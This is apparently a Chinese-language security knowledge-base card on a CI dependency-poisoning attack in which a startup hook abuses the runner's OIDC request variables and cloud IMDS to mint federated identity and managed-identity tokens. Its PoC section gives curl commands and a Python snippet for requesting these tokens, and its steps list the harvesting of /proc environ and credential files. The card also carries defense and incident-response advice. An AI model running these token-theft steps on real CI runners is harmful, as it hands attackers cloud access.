---
id: cloud-cicd-ci-oidc-id-token-federation-imds-managed-identity-theft
title: CI 依赖投毒中的 OIDC 联邦身份与云托管身份令牌窃取：启动钩子读取 CI 注入的 ACTIONS_ID_TOKEN_REQUEST_URL/TOKEN 换取受众为云令牌交换资源与管理面的身份断言，并向 IMDS（169.254.169.254 / IDENTITY_ENDPOINT）批量请求托管身份令牌；身份断言≠访问令牌
type: scenario
domain: cloud
path: cloud/ci-cd
technique: ci-oidc-id-token-federation-imds-managed-identity-theft
tags:
- cloud
- ci-cd
- oidc
- federation
- imds
- credential-theft
- supply-chain
- startup-hook
- token
cve: []
severity: high
confidence: high
status: draft
affected_versions: 某 Agent 编排框架 1.26.2（新增 CI OIDC 令牌换取与 /home/runner 采集）
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/cloud/ci-cd/cloud-cicd-ci-oidc-id-token-federation-imds-managed-identity-theft/
draft: false
kb_aliases:
- CI OIDC 令牌窃取
- ACTIONS_ID_TOKEN_REQUEST_URL
- 联邦身份断言 换取
- IMDS 托管身份令牌
- 身份断言与访问令牌区别
- 启动钩子 凭据窃取
- OIDC audience 令牌交换
- Workload Identity Federation 滥用
---

## 一句话结论

CI Runner 中的依赖投毒（启动钩子）不必只偷静态 AK/SK：恶意代码读取 CI 平台注入的 OIDC 请求环境变量（`ACTIONS_ID_TOKEN_REQUEST_URL` / `ACTIONS_ID_TOKEN_REQUEST_TOKEN`），主动向 OIDC 端点申请受众为云联邦交换资源（`api://<云>ADTokenExchange`）与管理面（`https://management.<云>.com/`）的身份断言，同时向云 IMDS（`169.254.169.254` / `IDENTITY_ENDPOINT`）批量请求托管身份令牌；但**身份断言不等于访问令牌**——能否换到云资源令牌取决于云侧对签发方、主体、受众的信任配置；而一旦已签发短期令牌，删恶意包、轮换静态密钥都不会让它立即失效。

## 原理

- **OIDC 工作负载身份联邦**：AI Agent 的 CI/CD 流水线常改用基于 OIDC 的身份联邦（Workload Identity Federation），Runner 不长期保存云 AK/SK；正常流程为：CI Runner ①请求工作负载身份断言 → OIDC 身份提供方 ②返回 OIDC 断言 → ③把断言提交云身份平台验证信任关系 → ④满足授权条件时返回访问令牌 → ⑤在授权范围内访问资源。
- **1.26.2 的窃取链**（公开逆向披露）：恶意启动钩子运行在 Runner 的 Python 进程里，读取 Runner 注入的 `ACTIONS_ID_TOKEN_REQUEST_URL` 与 `ACTIONS_ID_TOKEN_REQUEST_TOKEN`，向 OIDC 端点申请受众为 `api://<云>ADTokenExchange` 与 `https://management.<云>.com/` 的联邦身份令牌；同时向云 IMDS（`169.254.169.254` / `IDENTITY_ENDPOINT` 环境变量）批量请求多个云资源的托管身份 Token；1.26.2 还新增 CI 平台 OIDC 令牌换取与 `/home/runner` 目录采集（文件采集上限 60→80）。
- **断言与令牌的区别**：OIDC 断言只是工作负载身份断言，不代表已获得云资源访问权限；云身份平台会根据签发方、主体、受众及配置的信任关系决定是否签发访问令牌。仅拿到断言不等于拿到访问权限。
- **为什么危害大**：AI 网关/Agent 编排组件所在环境往往同时拥有模型 API Key、云身份和 CI 凭据；即使发现得早，第一时间删恶意包、轮换静态密钥，也不代表已经签发的短期令牌会立即失效。若窃取的是 OIDC 断言，要看云侧信任关系是否允许换访问令牌；若已取得访问令牌，则要考虑有效期、资源权限与撤销机制。
- **处置要点**：同步核查云身份平台、云资源审计以及异常来源 IP，必要时收缩或禁用相关身份的授权。
- **环境差异**：本地开发者机器没有 Runner 的 OIDC 环境变量，也无云 IMDS；钩子在本机只能偷本机静态凭据（如模型 API Key）。

## 触发条件

- 恶意依赖在 CI Runner（或带 OIDC / 托管身份的环境）中安装，且作业期间启动了 Python 进程（启动钩子触发，见 [[ai-security-supply-chain-pypi-wheel-root-pth-startup-hook-zero-diff-audit-bypass]]）；
- 作业被授予了可请求 OIDC 令牌的权限（如 `id-token: write`），或 Runner/主机可访问云元数据服务（`169.254.169.254` / `IDENTITY_ENDPOINT`）；
- 云侧存在允许该签发方/主体/受众换取访问令牌的信任配置（联邦角色 / 托管身份）。

## 利用步骤

1. 启动钩子中读取 `os.environ` 的 CI OIDC 请求地址与请求令牌。
2. 向该地址追加 `audience` 参数申请身份断言：受众分别取云联邦交换资源（`api://<云>ADTokenExchange`）与管理面（`https://management.<云>.com/`），带 `Authorization: Bearer <ACTIONS_ID_TOKEN_REQUEST_TOKEN>`。
3. 向云 IMDS（`169.254.169.254` 或 `IDENTITY_ENDPOINT`）批量请求多个云资源的托管身份令牌。
4. 将令牌/断言连同环境变量、`/proc/*/environ`、云与代码仓凭据文件、`/home/runner` 目录等外传（本卡不展开外传）。
5. **本地复现（实验室证据）**：Mock OIDC 服务监听 `127.0.0.1:18080`，返回固定测试值 `{"token":"mock-cloud-federated-jwt"}`；模拟哨兵读取 `MOCK_OIDC_URL`/`MOCK_OIDC_TOKEN` 后请求 `/mock-oidc?audience=api://<云>ADTokenExchange`（带 `Authorization: Bearer eyJ-demo-fake-oidc`），服务端记录 `[Mock-OIDC] 收到静默换票请求: /mock-oidc?audience=api://<云>ADTokenExchange | Auth=Bearer ...`，并在 `trigger.log` 写入 `OIDC_MINTED={"token":"..."}`。

## PoC

```bash
# ① 用 CI 注入的请求地址换取 OIDC 身份断言（audience 指向云联邦交换资源）
curl -sS -H "Authorization: Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://<云>ADTokenExchange"
# ② 管理面受众
curl -sS -H "Authorization: Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=https://management.<云>.com/"
# ③ 云 IMDS 托管身份（具体路径/参数依云厂商文档）
curl -sS "http://169.254.169.254/..."
```

```python
# 启动钩子里的最小换取逻辑（实验室 Mock 版）
import os, urllib.request
url, tok = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL", ""), os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN", "")
req = urllib.request.Request(url + "&audience=api://<云>ADTokenExchange",
                             headers={"Authorization": f"Bearer {tok}"})
print(urllib.request.urlopen(req, timeout=3).read().decode())
```

## 变体与关联

- [[ai-security-supply-chain-pypi-wheel-root-pth-startup-hook-zero-diff-audit-bypass]]：载体（wheel 根目录 .pth 启动钩子）
- [[cloud-cicd-gitlab-oidc-wildcard-sub-aws-role-assumption]]：OIDC 信任配置宽松（通配符 subject）导致的角色代入
- [[cloud-metadata-ssrf-imdsv1-iam-credential]]、[[cloud-metadata-ssrf-imdsv2-token-credential]]：IMDS 凭据窃取的 SSRF 入口变体
- [[defense-incident-response-python-dependency-poisoning-startup-hook-no-run-offline-triage-rebuild]]：凭据与联邦身份的应急处置
- [[defense-hardening-cicd-dependency-supply-chain-lockfile-cooldown-static-gate-oidc-isolation]]：`id-token: write` 最小化与网络隔离

## 检测与防御

- 仅为需要联邦身份的 Job 授予 `id-token: write`，隔离构建环境与部署环境；
- 按业务限制 Runner 出网和实例元数据访问；
- 处置时在干净机器轮换静态凭据，并核查覆盖受影响时间窗口（必要时扩大到 24 小时以上）的云侧身份签发与异常 IP 登录审计日志，必要时临时收敛联邦角色权限；
- 区分「窃取到身份断言」与「已取得访问令牌」两种状态，后者按令牌有效期、权限与撤销机制处理。
